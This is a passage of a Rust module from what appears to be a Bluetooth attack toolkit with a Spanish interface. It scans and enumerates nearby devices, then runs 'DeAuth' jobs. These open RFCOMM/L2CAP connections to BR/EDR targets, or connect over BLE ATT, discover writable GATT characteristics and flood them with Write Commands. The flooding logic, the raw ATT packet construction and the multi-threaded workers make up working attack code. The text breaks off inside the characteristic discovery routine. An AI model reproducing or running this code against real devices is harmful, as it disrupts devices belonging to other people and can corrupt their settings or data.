//! Bounded Bluetooth/BLE analysis and DeAuth jobs.
//!
//! Discovery and enumeration use the BlueZ command-line tools. BR/EDR DeAuth
//! opens real RFCOMM/L2CAP sockets through libc; BLE DeAuth discovers writable
//! GATT characteristics over an LE ATT socket and floods them with Write
//! Commands. Every job has a hard deadline and a cancellation flag.
//!
//! Runtime requirements:
//! - Linux with a Bluetooth adapter, BlueZ tools (`bluetoothctl`, and optionally
//!   `hcitool`/`sdptool`), and permissions to access Bluetooth (normally root).
//! - rfkill must not block Bluetooth; `bluetooth.service` should be active.
//! - Raw L2CAP/RFCOMM operations require sufficient privileges; failures are
//!   reported in the UI instead of panicking.

use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex, MutexGuard};
use std::thread::{self, JoinHandle};
use std::time::{Duration, Instant};

use crate::core::validation::{mac_bytes, normalize_mac};

pub const SCAN_SECONDS: u64 = 5;
pub const MAX_ATTACK_SECONDS: u64 = 180;
pub const ATTACK_DURATIONS: &[u64] = &[10, 30, 60, 180];
pub const PACKET_SIZES: &[u32] = &[128, 256, 512, 1024];
pub const THREAD_COUNTS: &[u32] = &[1, 2, 4];
pub const PROTOCOLS: &[&str] = &["RFCOMM", "L2CAP"];
const MAX_NAME_RESOLUTIONS: usize = 16;
const MAX_BREDR_CLASSIFICATIONS: usize = 32;
const DEVICE_PROPERTY_PREFIXES: &[&str] = &[
    "RSSI:",
    "UUID:",
    "TXPOWER:",
    "MANUFACTURERDATA",
    "SERVICEDATA",
    "CONNECTED:",
    "PAIRED:",
    "TRUSTED:",
    "BLOCKED:",
    "LEGACYPAIRING:",
    "MODALIAS:",
    "ADAPTER:",
    "SERVICESRESOLVED:",
    "DISCOVERING:",
    "CLASS:",
    "ICON:",
];

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Mode {
    Ble,
    Bredr,
}

impl Mode {
    pub fn label(self) -> &'static str {
        match self {
            Mode::Ble => "BLE",
            Mode::Bredr => "BR/EDR",
        }
    }

    pub fn from_index(index: usize) -> Self {
        if index == 1 {
            Mode::Bredr
        } else {
            Mode::Ble
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Kind {
    Scan,
    Enum,
    Deauth,
}

impl Kind {
    pub fn label(self) -> &'static str {
        match self {
            Kind::Scan => "ESCANEO",
            Kind::Enum => "ENUMERACION",
            Kind::Deauth => "DEAUTH",
        }
    }
}

#[derive(Debug, Clone)]
#[allow(dead_code)]
pub struct Device {
    pub address: String,
    pub name: String,
    pub kind: String,
    pub rssi: Option<i16>,
    pub class: Option<u32>,
}

#[derive(Debug, Clone)]
#[allow(dead_code)]
pub struct Characteristic {
    pub uuid: String,
    pub description: String,
    pub properties: Vec<String>,
}

#[derive(Debug, Clone)]
#[allow(dead_code)]
pub struct Service {
    pub name: String,
    pub description: String,
    pub protocol: String,
    pub port: u16,
    pub uuid: String,
    pub characteristics: Vec<Characteristic>,
}

#[derive(Debug, Clone)]
pub struct JobSnapshot {
    pub kind: Kind,
    pub running: bool,
    pub message: String,
    pub devices: Vec<Device>,
    pub services: Vec<Service>,
    pub events: Vec<String>,
    pub started_at: Option<Instant>,
}

impl Default for JobSnapshot {
    fn default() -> Self {
        Self {
            kind: Kind::Scan,
            running: false,
            message: "LISTO PARA ANALIZAR".to_string(),
            devices: Vec::new(),
            services: Vec::new(),
            events: Vec::new(),
            started_at: None,
        }
    }
}

struct JobInner {
    kind: Kind,
    running: bool,
    message: String,
    devices: Vec<Device>,
    services: Vec<Service>,
    events: Vec<String>,
    started_at: Option<Instant>,
}

struct Job {
    inner: Arc<Mutex<JobInner>>,
    cancel: Arc<AtomicBool>,
    _handle: JoinHandle<()>,
}

#[derive(Clone)]
struct JobContext {
    inner: Arc<Mutex<JobInner>>,
    cancel: Arc<AtomicBool>,
}

impl JobContext {
    fn lock(&self) -> MutexGuard<'_, JobInner> {
        self.inner
            .lock()
            .unwrap_or_else(|poison| poison.into_inner())
    }

    fn cancelled(&self) -> bool {
        self.cancel.load(Ordering::SeqCst)
    }

    fn set_message(&self, message: impl Into<String>) {
        self.lock().message = message.into();
    }

    fn set_devices(&self, devices: Vec<Device>) {
        self.lock().devices = devices;
    }

    fn set_services(&self, services: Vec<Service>) {
        self.lock().services = services;
    }

    fn event(&self, text: impl Into<String>) {
        let text: String = text.into().chars().take(34).collect();
        let mut inner = self.lock();
        inner.events.push(text);
        if inner.events.len() > 8 {
            inner.events.remove(0);
        }
    }
}

pub struct BluetoothEngine {
    job: Option<Job>,
    pub ble_available: bool,
    pub bredr_available: bool,
    pub bredr_discovery_available: bool,
}

impl BluetoothEngine {
    pub fn new() -> Self {
        let adapter = bluetooth_adapter_present();
        let bluetoothctl = command_exists("bluetoothctl");
        let hcitool = command_exists("hcitool");
        Self {
            job: None,
            ble_available: adapter && bluetoothctl,
            bredr_available: adapter && (bluetoothctl || hcitool),
            bredr_discovery_available: adapter && (bluetoothctl || hcitool),
        }
    }

    pub fn snapshot(&self) -> JobSnapshot {
        let Some(job) = &self.job else {
            return JobSnapshot::default();
        };
        let inner = job
            .inner
            .lock()
            .unwrap_or_else(|poison| poison.into_inner());
        JobSnapshot {
            kind: inner.kind,
            running: inner.running,
            message: inner.message.clone(),
            devices: inner.devices.clone(),
            services: inner.services.clone(),
            events: inner.events.clone(),
            started_at: inner.started_at,
        }
    }

    pub fn is_running(&self) -> bool {
        self.job
            .as_ref()
            .map(|job| {
                job.inner
                    .lock()
                    .unwrap_or_else(|poison| poison.into_inner())
                    .running
            })
            .unwrap_or(false)
    }

    pub fn cancel(&self) {
        let Some(job) = &self.job else { return };
        job.cancel.store(true, Ordering::SeqCst);
        let mut inner = job
            .inner
            .lock()
            .unwrap_or_else(|poison| poison.into_inner());
        if inner.running {
            inner.running = false;
            inner.message = "Cancelado".to_string();
        }
    }

    pub fn start_scan(&mut self, mode: Mode) -> Result<(), String> {
        self.require_mode(mode, true)?;
        self.start_job(Kind::Scan, move |context| run_scan(context, mode))
    }

    pub fn start_enumeration(&mut self, address: &str, mode: Mode) -> Result<(), String> {
        self.require_mode(mode, true)?;
        let target = normalize_mac(address)?;
        self.start_job(Kind::Enum, move |context| {
            run_enumeration(context, target, mode)
        })
    }

    #[allow(clippy::too_many_arguments)]
    pub fn start_deauth(
        &mut self,
        address: &str,
        mode: Mode,
        protocol: &str,
        port: u16,
        packet_size: u32,
        workers: u32,
        duration: u64,
    ) -> Result<(), String> {
        let target = validate_deauth_parameters(
            address,
            mode,
            protocol,
            port,
            packet_size,
            workers,
            duration,
        )?;
        self.require_mode(mode, false)?;
        let protocol = protocol.to_string();
        self.start_job(Kind::Deauth, move |context| {
            run_deauth(
                context,
                target,
                mode,
                protocol,
                port,
                packet_size,
                workers,
                duration,
            )
        })
    }

    fn require_mode(&self, mode: Mode, needs_discovery: bool) -> Result<(), String> {
        match mode {
            Mode::Ble if !self.ble_available => {
                Err("Falta bluetoothctl o un adaptador Bluetooth (instala bluez).".to_string())
            }
            Mode::Bredr if !self.bredr_available => {
                Err("Falta soporte BR/EDR (adaptador Bluetooth/bluez).".to_string())
            }
            Mode::Bredr if needs_discovery && !self.bredr_discovery_available => {
                Err("Falta hcitool o bluetoothctl para escanear/enumerar BR/EDR.".to_string())
            }
            _ => Ok(()),
        }
    }

    fn start_job<F>(&mut self, kind: Kind, runner: F) -> Result<(), String>
    where
        F: FnOnce(JobContext) + Send + 'static,
    {
        if self.is_running() {
            return Err("Ya hay una tarea Bluetooth en curso".to_string());
        }
        let inner = Arc::new(Mutex::new(JobInner {
            kind,
            running: true,
            message: format!("{} en curso", kind.label()),
            devices: Vec::new(),
            services: Vec::new(),
            events: Vec::new(),
            started_at: Some(Instant::now()),
        }));
        let cancel = Arc::new(AtomicBool::new(false));
        let context = JobContext {
            inner: inner.clone(),
            cancel: cancel.clone(),
        };
        let worker_inner = inner.clone();
        let worker_cancel = cancel.clone();
        let handle = thread::spawn(move || {
            let result = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| runner(context)));
            let mut guard = worker_inner
                .lock()
                .unwrap_or_else(|poison| poison.into_inner());
            guard.running = false;
            if result.is_err() {
                guard.message = "Fallo: error interno".to_string();
            } else if !worker_cancel.load(Ordering::SeqCst)
                && guard.message == format!("{} en curso", kind.label())
            {
                guard.message = format!("{}: finalizado", kind.label());
            }
        });
        self.job = Some(Job {
            inner,
            cancel,
            _handle: handle,
        });
        Ok(())
    }
}

impl Default for BluetoothEngine {
    fn default() -> Self {
        Self::new()
    }
}

// ---------------------------------------------------------------------------
// Validation
// ---------------------------------------------------------------------------

pub fn port_for_protocol(protocol: &str) -> u16 {
    match protocol {
        "L2CAP" => 0x1001,
        _ => 1,
    }
}

pub fn validate_deauth_parameters(
    address: &str,
    mode: Mode,
    protocol: &str,
    port: u16,
    packet_size: u32,
    workers: u32,
    duration: u64,
) -> Result<String, String> {
    let target = normalize_mac(address)?;
    match mode {
        Mode::Ble => {
            if protocol != "GATT" {
                return Err("Protocolo no valido".to_string());
            }
            // El puerto no aplica en BLE/GATT (ATT sobre L2CAP CID fijo).
        }
        Mode::Bredr => {
            if !PROTOCOLS.contains(&protocol) {
                return Err("Protocolo no valido".to_string());
            }
            if port == 0 {
                return Err("Puerto fuera de rango".to_string());
            }
            if protocol == "RFCOMM" && port > 30 {
                return Err("Puerto RFCOMM fuera de rango".to_string());
            }
            if protocol == "L2CAP" {
                if port % 2 == 0 {
                    return Err("PSM L2CAP invalido".to_string());
                }
                if cfg!(windows) {
                    return Err("L2CAP no disponible en Windows".to_string());
                }
            }
        }
    }
    if !(1..=1024).contains(&packet_size) {
        return Err("Tamano de paquete fuera de rango".to_string());
    }
    if !THREAD_COUNTS.contains(&workers) {
        return Err("Numero de hilos no permitido".to_string());
    }
    if !(1..=MAX_ATTACK_SECONDS).contains(&duration) {
        return Err("Duracion fuera de rango".to_string());
    }
    Ok(target)
}

// ---------------------------------------------------------------------------
// Job bodies
// ---------------------------------------------------------------------------

fn run_scan(context: JobContext, mode: Mode) {
    let result = match mode {
        Mode::Ble => scan_ble(),
        Mode::Bredr => scan_bredr(),
    };
    if context.cancelled() {
        return;
    }
    match result {
        Ok(mut devices) => {
            resolve_unknown_device_names(&mut devices);
            if context.cancelled() {
                return;
            }
            let count = devices.len();
            context.set_devices(devices);
            context.set_message(format!("{count} dispositivos"));
        }
        Err(error) => context.set_message(format!("Fallo: {error}")),
    }
}

fn run_enumeration(context: JobContext, target: String, mode: Mode) {
    let result = match mode {
        Mode::Ble => enumerate_ble(&target),
        Mode::Bredr => enumerate_bredr(&target),
    };
    if context.cancelled() {
        return;
    }
    match result {
        Ok(services) => {
            let count = services.len();
            context.set_services(services);
            context.set_message(format!("{count} servicios"));
        }
        Err(error) => context.set_message(format!("Fallo: {error}")),
    }
}

#[allow(clippy::too_many_arguments)]
fn run_deauth(
    context: JobContext,
    target: String,
    mode: Mode,
    protocol: String,
    port: u16,
    packet_size: u32,
    workers: u32,
    duration: u64,
) {
    let deadline = Instant::now() + Duration::from_secs(duration);
    match mode {
        Mode::Ble => {
            thread::scope(|scope| {
                for worker_id in 1..=workers {
                    let context = context.clone();
                    let target = target.clone();
                    scope.spawn(move || {
                        ble_worker(&context, worker_id, &target, packet_size, deadline)
                    });
                }
            });
        }
        Mode::Bredr => {
            let Ok(bytes) = mac_bytes(&target) else {
                context.set_message("Fallo: MAC invalida".to_string());
                return;
            };
            thread::scope(|scope| {
                for worker_id in 1..=workers {
                    let context = context.clone();
                    let protocol = protocol.clone();
                    scope.spawn(move || {
                        bredr_worker(
                            &context,
                            worker_id,
                            bytes,
                            &protocol,
                            port,
                            packet_size,
                            deadline,
                        )
                    });
                }
            });
        }
    }
    if context.cancelled() {
        context.set_message("Ataque cancelado");
    } else {
        context.set_message(format!("DEAUTH: {duration}s completados"));
    }
}

// ---------------------------------------------------------------------------
// BlueZ discovery / enumeration
// ---------------------------------------------------------------------------

fn scan_ble() -> Result<Vec<Device>, String> {
    let timeout = SCAN_SECONDS.to_string();
    // Prefer bluetoothctl --timeout: it blocks and emits [NEW] Device events.
    let refs = ["bluetoothctl", "--timeout", timeout.as_str(), "scan", "on"];
    let mut any_success = false;
    let mut last_error = None;

    match run_scan_command(&refs) {
        Ok(output) => {
            any_success = true;
            let lower = output.to_ascii_lowercase();
            let unsupported = lower.contains("unknown option")
                || lower.contains("invalid option")
                || lower.contains("unknown command");
            if !unsupported {
                let devices = parse_scan_output(&output, "BLE");
                if !devices.is_empty() {
                    return Ok(devices);
                }
            }
        }
        Err(error) => last_error = Some(error),
    }

    // Cached devices are useful when a scan just finished or the adapter is
    // still discovering. They are also the only name source for hcitool.
    if let Ok(known) = run_scan_command(&["bluetoothctl", "devices"]) {
        any_success = true;
        let devices = parse_scan_output(&known, "BLE");
        if !devices.is_empty() {
            return Ok(devices);
        }
    }

    // BlueZ versions without `--timeout` cannot run `scan on` from a
    // non-interactive process. hcitool lescan does block, so run it with a
    // hard deadline and collect the partial output.
    match scan_ble_hcitool() {
        Ok(devices) => {
            any_success = true;
            if !devices.is_empty() {
                return Ok(devices);
            }
        }
        Err(error) => {
            last_error.get_or_insert(error);
        }
    }

    if any_success {
        Ok(Vec::new())
    } else {
        Err(last_error.unwrap_or_else(|| "sin resultados BLE".to_string()))
    }
}

fn scan_bredr() -> Result<Vec<Device>, String> {
    let timeout = SCAN_SECONDS.to_string();
    let attempts: [&[&str]; 2] = [
        &["hcitool", "scan"][..],
        &[
            "bluetoothctl",
            "--timeout",
            timeout.as_str(),
            "scan",
            "bredr",
        ][..],
    ];
    let mut any_success = false;
    let mut last_error = None;
    for args in attempts {
        match run_scan_command(args) {
            Ok(output) => {
                any_success = true;
                let devices = parse_scan_output(&output, "BR/EDR");
                if !devices.is_empty() {
                    return Ok(filter_bredr_devices(devices));
                }
            }
            Err(error) => {
                last_error.get_or_insert(error);
            }
        }
    }
    if let Ok(output) = run_scan_command(&["bluetoothctl", "devices"]) {
        any_success = true;
        let devices = parse_scan_output(&output, "BR/EDR");
        let devices = filter_bredr_devices(devices);
        if !devices.is_empty() {
            return Ok(devices);
        }
    }
    if any_success {
        Ok(Vec::new())
    } else {
        Err(last_error.unwrap_or_else(|| "sin resultados BR/EDR".to_string()))
    }
}

fn filter_bredr_devices(mut devices: Vec<Device>) -> Vec<Device> {
    let mut checked = 0usize;
    devices.retain(|device| {
        if checked >= MAX_BREDR_CLASSIFICATIONS {
            return true;
        }
        checked += 1;
        looks_like_bredr(&device.address)
    });
    devices
}

fn looks_like_bredr(address: &str) -> bool {
    let Ok(output) = run_scan_command(&["bluetoothctl", "info", address]) else {
        return true;
    };
    let upper = output.to_ascii_uppercase();
    if upper.contains("CLASS: 0X") {
        return true;
    }
    if upper.contains("00001800-0000-1000") {
        return false;
    }
    true
}

#[cfg(not(windows))]
fn scan_ble_hcitool() -> Result<Vec<Device>, String> {
    let output = run_with_timeout(
        "hcitool",
        &["lescan", "--duplicates"],
        Duration::from_secs(SCAN_SECONDS),
    )?;
    let devices = parse_scan_output(&output, "BLE");
    if !devices.is_empty() {
        return Ok(devices);
    }
    if let Ok(known) = run_scan_command(&["bluetoothctl", "devices"]) {
        return Ok(parse_scan_output(&known, "BLE"));
    }
    Ok(Vec::new())
}

#[cfg(windows)]
fn scan_ble_hcitool() -> Result<Vec<Device>, String> {
    Err("hcitool no disponible".to_string())
}

#[cfg(not(windows))]
fn run_with_timeout(program: &str, args: &[&str], timeout: Duration) -> Result<String, String> {
    if !command_exists(program) {
        return Err(format!("falta {program}"));
    }
    let mut child = std::process::Command::new(program)
        .args(args)
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .spawn()
        .map_err(|error| format!("{program}: {error}"))?;
    let deadline = Instant::now() + timeout;
    loop {
        match child.try_wait() {
            Ok(Some(_)) => break,
            Ok(None) if Instant::now() >= deadline => {
                let _ = child.kill();
                break;
            }
            Ok(None) => sleep_ms(50),
            Err(error) => {
                let _ = child.kill();
                let _ = child.wait();
                return Err(format!("{program}: {error}"));
            }
        }
    }
    let output = child
        .wait_with_output()
        .map_err(|error| format!("{program}: {error}"))?;
    let stdout = String::from_utf8_lossy(&output.stdout);
    let stderr = String::from_utf8_lossy(&output.stderr);
    let mut text = stdout.to_string();
    let has_stderr = !stderr.trim().is_empty();
    if has_stderr && !text.is_empty() && !text.ends_with('\n') {
        text.push('\n');
    }
    if has_stderr {
        text.push_str(&stderr);
    }
    if text.trim().is_empty() {
        let detail = if stderr.trim().is_empty() {
            "sin salida".to_string()
        } else {
            stderr.trim().chars().take(120).collect::<String>()
        };
        return Err(format!("{program}: {detail}"));
    }
    Ok(strip_ansi(&text))
}

fn run_scan_command(arguments: &[&str]) -> Result<String, String> {
    let Some(program) = arguments.first() else {
        return Err("comando vacio".to_string());
    };
    if !command_exists(program) {
        return Err(format!("falta {program}"));
    }
    let output = std::process::Command::new(program)
        .args(&arguments[1..])
        .output()
        .map_err(|error| format!("{program}: {error}"))?;
    let stdout = String::from_utf8_lossy(&output.stdout);
    let stderr = String::from_utf8_lossy(&output.stderr);
    if !output.status.success() {
        let detail = if stderr.trim().is_empty() {
            stdout.trim()
        } else {
            stderr.trim()
        };
        let detail = if detail.is_empty() {
            "fallo sin detalle".to_string()
        } else {
            detail.chars().take(120).collect::<String>()
        };
        return Err(format!("{program}: {detail}"));
    }
    let mut text = stdout.to_string();
    let has_stderr = !stderr.trim().is_empty();
    if has_stderr && !text.is_empty() && !text.ends_with('\n') {
        text.push('\n');
    }
    if has_stderr {
        text.push_str(&stderr);
    }
    if text.trim().is_empty() {
        return Err(format!("{program} no devolvio resultados"));
    }
    Ok(strip_ansi(&text))
}

fn enumerate_ble(target: &str) -> Result<Vec<Service>, String> {
    let output = run_scan_command(&["bluetoothctl", "info", target])?;
    let services = parse_info_services(&output);
    if services.is_empty() {
        return Err(format!("{target} no expone servicios GATT"));
    }
    Ok(services)
}

fn enumerate_bredr(target: &str) -> Result<Vec<Service>, String> {
    if command_exists("sdptool") {
        if let Ok(output) = run_scan_command(&["sdptool", "browse", target]) {
            let services = parse_sdptool_output(&output);
            if !services.is_empty() {
                return Ok(services);
            }
        }
    }
    let output = run_scan_command(&["bluetoothctl", "info", target])?;
    let services = parse_info_services(&output);
    if services.is_empty() {
        return Err(format!("{target} no expone servicios SDP"));
    }
    Ok(services)
}

/// Extract devices from `bluetoothctl` or `hcitool scan` output.
pub fn parse_scan_output(output: &str, kind: &str) -> Vec<Device> {
    let mut devices: Vec<Device> = Vec::new();
    for raw_line in output.lines() {
        let line = raw_line.trim();
        let (address, raw_name) = if let Some(position) = line.find("Device ") {
            let rest = &line[position + 7..];
            let mut parts = rest.splitn(2, char::is_whitespace);
            let address = parts.next().unwrap_or("").trim();
            let raw_name = parts.next().unwrap_or("").trim();
            (address, raw_name)
        } else {
            let mut parts = line.splitn(2, char::is_whitespace);
            let address = parts.next().unwrap_or("").trim();
            let raw_name = parts.next().unwrap_or("").trim();
            (address, raw_name)
        };
        let Ok(address) = normalize_mac(address) else {
            continue;
        };

        let parsed_name = parse_device_name(raw_name)
            .filter(|name| normalize_mac(name).is_err() && !name.eq_ignore_ascii_case(&address));
        if let Some(existing) = devices.iter_mut().find(|device| device.address == address) {
            if is_unknown_device_name(&existing.name) {
                if let Some(name) = parsed_name {
                    existing.name = name;
                }
            }
            continue;
        }
        if parsed_name.is_none() && is_property_line(raw_name) {
            continue;
        }
        devices.push(Device {
            address,
            name: parsed_name.unwrap_or_else(|| "DESCONOCIDO".to_string()),
            kind: kind.to_string(),
            rssi: None,
            class: None,
        });
    }
    devices
}

fn is_unknown_device_name(name: &str) -> bool {
    let trimmed = name.trim();
    trimmed.is_empty()
        || trimmed.eq_ignore_ascii_case("desconocido")
        || trimmed.eq_ignore_ascii_case("unknown")
        || trimmed.eq_ignore_ascii_case("n/a")
        || trimmed.eq_ignore_ascii_case("(unknown)")
}

fn is_property_line(raw: &str) -> bool {
    let upper = raw.trim().to_ascii_uppercase();
    DEVICE_PROPERTY_PREFIXES
        .iter()
        .any(|prefix| upper.starts_with(prefix))
}

fn parse_device_name(raw: &str) -> Option<String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return None;
    }
    let value = trimmed
        .strip_prefix("Name:")
        .or_else(|| trimmed.strip_prefix("Alias:"))
        .map(str::trim)
        .unwrap_or(trimmed);
    if value.is_empty() || is_unknown_device_name(value) {
        return None;
    }
    if is_property_line(value) {
        return None;
    }
    Some(value.to_string())
}

fn parse_device_name_from_info(output: &str) -> Option<String> {
    let mut name = None;
    let mut alias = None;
    for raw_line in output.lines() {
        let line = raw_line.trim();
        if let Some(value) = line.strip_prefix("Alias:") {
            let value = value.trim();
            if !is_unknown_device_name(value) {
                alias = Some(value.to_string());
            }
        } else if let Some(value) = line.strip_prefix("Name:") {
            let value = value.trim();
            if !is_unknown_device_name(value) {
                name = Some(value.to_string());
            }
        }
    }
    alias.or(name)
}

fn resolve_unknown_device_names(devices: &mut [Device]) {
    for device in devices.iter_mut().take(MAX_NAME_RESOLUTIONS) {
        if !is_unknown_device_name(&device.name) {
            continue;
        }
        if let Ok(output) = run_scan_command(&["bluetoothctl", "info", &device.address]) {
            if let Some(name) = parse_device_name_from_info(&output) {
                device.name = name;
                continue;
            }
        }
        if let Ok(output) = run_scan_command(&["hcitool", "name", &device.address]) {
            let name = output.lines().next().unwrap_or("").trim();
            if !is_unknown_device_name(name) && normalize_mac(name).is_err() {
                device.name = name.to_string();
            }
        }
    }
}

/// Extract GATT/SDP services from `bluetoothctl info` output.
pub fn parse_info_services(output: &str) -> Vec<Service> {
    let mut services = Vec::new();
    for raw_line in output.lines() {
        let line = raw_line.trim();
        let Some(rest) = line.strip_prefix("UUID:") else {
            continue;
        };
        let rest = rest.trim();
        let (uuid, name) = match (rest.find('('), rest.rfind(')')) {
            (Some(open), Some(close)) if close > open => (
                rest[open + 1..close].trim().to_string(),
                rest[..open].trim().to_string(),
            ),
            _ => (rest.to_string(), "SERVICIO".to_string()),
        };
        if uuid.is_empty() {
            continue;
        }
        services.push(Service {
            name: if name.is_empty() {
                "SERVICIO".to_string()
            } else {
                name
            },
            description: format!("UUID: {uuid}"),
            protocol: "GATT".to_string(),
            port: 0,
            uuid,
            characteristics: Vec::new(),
        });
    }
    services
}

/// Extract services from `sdptool browse` output.
pub fn parse_sdptool_output(output: &str) -> Vec<Service> {
    let mut services = Vec::new();
    let mut name = String::new();
    let mut protocol = String::new();
    let mut port = 0u16;
    let mut uuid = String::new();
    let mut in_block = false;

    let flush = |services: &mut Vec<Service>,
                 name: &mut String,
                 protocol: &mut String,
                 port: &mut u16,
                 uuid: &mut String,
                 in_block: &mut bool| {
        if !*in_block {
            return;
        }
        if name.is_empty() && uuid.is_empty() {
            *in_block = false;
            return;
        }
        services.push(Service {
            name: if name.is_empty() {
                "DESCONOCIDO".to_string()
            } else {
                name.clone()
            },
            description: "SDP".to_string(),
            protocol: if protocol.is_empty() {
                "SDP".to_string()
            } else {
                protocol.clone()
            },
            port: *port,
            uuid: if uuid.is_empty() {
                "N/A".to_string()
            } else {
                uuid.clone()
            },
            characteristics: Vec::new(),
        });
        name.clear();
        protocol.clear();
        *port = 0;
        uuid.clear();
        *in_block = false;
    };

    for raw_line in output.lines() {
        let line = raw_line.trim();
        if line.is_empty() {
            flush(
                &mut services,
                &mut name,
                &mut protocol,
                &mut port,
                &mut uuid,
                &mut in_block,
            );
            continue;
        }
        if let Some(value) = line.strip_prefix("Service Name:") {
            flush(
                &mut services,
                &mut name,
                &mut protocol,
                &mut port,
                &mut uuid,
                &mut in_block,
            );
            name = value.trim().to_string();
            in_block = true;
        } else if line.starts_with("Service RecHandle:") {
            in_block = true;
        } else if line.contains("RFCOMM") {
            protocol = "RFCOMM".to_string();
        } else if line.contains("L2CAP") {
            protocol = "L2CAP".to_string();
        } else if let Some(value) = line.strip_prefix("Channel:") {
            port = parse_number(value).unwrap_or(port);
        } else if let Some(value) = line.strip_prefix("PSM:") {
            port = parse_number(value).unwrap_or(port);
        } else if let Some(value) = line.strip_prefix("UUID") {
            uuid = value.trim().trim_start_matches(':').trim().to_string();
        }
    }
    flush(
        &mut services,
        &mut name,
        &mut protocol,
        &mut port,
        &mut uuid,
        &mut in_block,
    );
    services
}

fn parse_number(value: &str) -> Option<u16> {
    let value = value.trim();
    if let Some(hex) = value
        .strip_prefix("0x")
        .or_else(|| value.strip_prefix("0X"))
    {
        u16::from_str_radix(hex, 16).ok()
    } else {
        value.parse().ok()
    }
}

fn strip_ansi(text: &str) -> String {
    let mut output = String::with_capacity(text.len());
    let mut characters = text.chars();
    while let Some(character) = characters.next() {
        if character == '\u{1b}' {
            for next in characters.by_ref() {
                if next.is_ascii_alphabetic() {
                    break;
                }
            }
        } else {
            output.push(character);
        }
    }
    output
}

fn command_exists(name: &str) -> bool {
    crate::core::process_manager::find_executable(name).is_some()
}

fn bluetooth_adapter_present() -> bool {
    #[cfg(target_os = "linux")]
    {
        std::fs::read_dir("/sys/class/bluetooth")
            .map(|mut entries| entries.next().is_some())
            .unwrap_or(false)
    }
    #[cfg(not(target_os = "linux"))]
    {
        false
    }
}

fn sleep_ms(milliseconds: u64) {
    thread::sleep(Duration::from_millis(milliseconds));
}

// ---------------------------------------------------------------------------
// BLE ATT flood
// ---------------------------------------------------------------------------

fn ble_worker(
    context: &JobContext,
    worker_id: u32,
    target: &str,
    packet_size: u32,
    deadline: Instant,
) {
    while !context.cancelled() && Instant::now() < deadline {
        match ble_gatt_attack(context, worker_id, target, packet_size, deadline) {
            Ok(writes) => context.event(format!("H{worker_id} {writes} escrituras")),
            Err(error) => context.event(format!("H{worker_id}: {error}")),
        }
        sleep_ms(250);
    }
}

#[cfg(any(test, target_os = "linux"))]
fn negotiated_mtu(client_mtu: u16, server_mtu: u16) -> u16 {
    client_mtu.min(server_mtu).clamp(23, 517)
}

#[cfg(any(test, target_os = "linux"))]
fn build_write_command(handle: u16, payload: &[u8]) -> Vec<u8> {
    let mut packet = Vec::with_capacity(3 + payload.len());
    packet.push(0x52);
    packet.extend_from_slice(&handle.to_le_bytes());
    packet.extend_from_slice(payload);
    packet
}

#[cfg(target_os = "linux")]
fn att_exchange_mtu(socket: i32, client_mtu: u16) -> Option<u16> {
    let packet = [0x02, (client_mtu & 0xFF) as u8, (client_mtu >> 8) as u8];
    let response = att_request(socket, &packet).ok()?;
    if response.len() < 3 || response[0] != 0x03 {
        return None;
    }
    let server_mtu = u16::from_le_bytes([response[1], response[2]]);
    Some(negotiated_mtu(client_mtu, server_mtu))
}

#[cfg(target_os = "linux")]
fn ble_gatt_attack(
    context: &JobContext,
    worker_id: u32,
    target: &str,
    packet_size: u32,
    deadline: Instant,
) -> Result<u64, String> {
    let bytes = mac_bytes(target)?;
    let socket = att_connect(&bytes, deadline)?;
    let mtu = att_exchange_mtu(socket.0, 247).unwrap_or(23);
    let max_payload = (mtu as usize).saturating_sub(3).max(1);
    let payload_len = ((packet_size as usize).clamp(1, 1024)).min(max_payload);
    context.event(format!("H{worker_id} MTU {mtu} payload {payload_len}B"));
    let handles = att_discover(socket.0)?;
    if handles.is_empty() {
        return Err("sin escritura".to_string());
    }
    let payload = vec![0xFFu8; payload_len];
    let mut writes = 0u64;
    while !context.cancelled() && Instant::now() < deadline {
        for handle in &handles {
            if context.cancelled() || Instant::now() >= deadline {
                break;
            }
            let packet = build_write_command(*handle, &payload);
            send_all(socket.0, &packet)?;
            writes += 1;
            if writes % 32 == 0 {
                context.event(format!("H{worker_id} {handle:04X} {}B", payload.len()));
            }
        }
        sleep_ms(100);
    }
    Ok(writes)
}

#[cfg(not(target_os = "linux"))]
fn ble_gatt_attack(
    _context: &JobContext,
    _worker_id: u32,
    _target: &str,
    _packet_size: u32,
    _deadline: Instant,
) -> Result<u64, String> {
    Err("BLE no disponible".to_string())
}

#[cfg(target_os = "linux")]
fn att_connect(address: &[u8; 6], deadline: Instant) -> Result<Fd, String> {
    let remaining = deadline
        .saturating_duration_since(Instant::now())
        .as_millis()
        .min(3000) as i32;
    let timeout = remaining.max(500);
    let mut last_error = None;
    for address_type in [1u8, 2u8] {
        let socket_address = SockaddrL2 {
            family: AF_BLUETOOTH as u16,
            psm: 0,
            bdaddr: *address,
            cid: ATT_CID,
            bdaddr_type: address_type,
        };
        match connect_socket(
            BTPROTO_L2CAP,
            &socket_address as *const _ as *const libc::sockaddr,
            std::mem::size_of::<SockaddrL2>() as u32,
            timeout,
        ) {
            Ok(socket) => return Ok(socket),
            Err(error) => last_error = Some(error),
        }
    }
    Err(format!(
        "ATT fallo: {}",
        last_error.unwrap_or_else(|| "sin detalle".to_string())
    ))
}

#[cfg(target_os = "linux")]
fn att_discover(socket: i32) -> Result<Vec<u16>, String> {
    // Best-effort MTU exchange; some devices answer with an error, which is
    // harmless because the default ATT MTU still allows 20-byte writes.
    let _ = att_request(socket, &[0x02, 0x17, 0x00]);
    let mut handles = Vec::new();
    let mut start = 1u16;
    loop {
        let request = [
            0x08,
            (start & 0xFF) as u8,
            (start >> 8) as u8,
            0xFF,
            0xFF,
            0x03,
            0x28,
        ];
        let response = match att_request(socket, &request) {
            Ok(response) => response,
            Err(_) => break,
        };
        if response.len() < 2 || response[0] != 0x09 {
            break;
        }
        let entry_length = response[1] as usize;
        if entry_length < 5 {
            break;
        }
        let data = &response[2..];
        let mut last_handle = 0u16;
        let mut found = false;
        for entry in data.chunks(entry_length) {
            if entry.len() < entry_length {
                break;
            }
            let declaration_handle = u16::from_le_bytes([entry[0], entry[1]]);
            let properties = entry[2];
            let value_handle = u16::from_le_bytes([entry[3], entry[4]]);
            last_handle = declaration_handle;
            found = true;
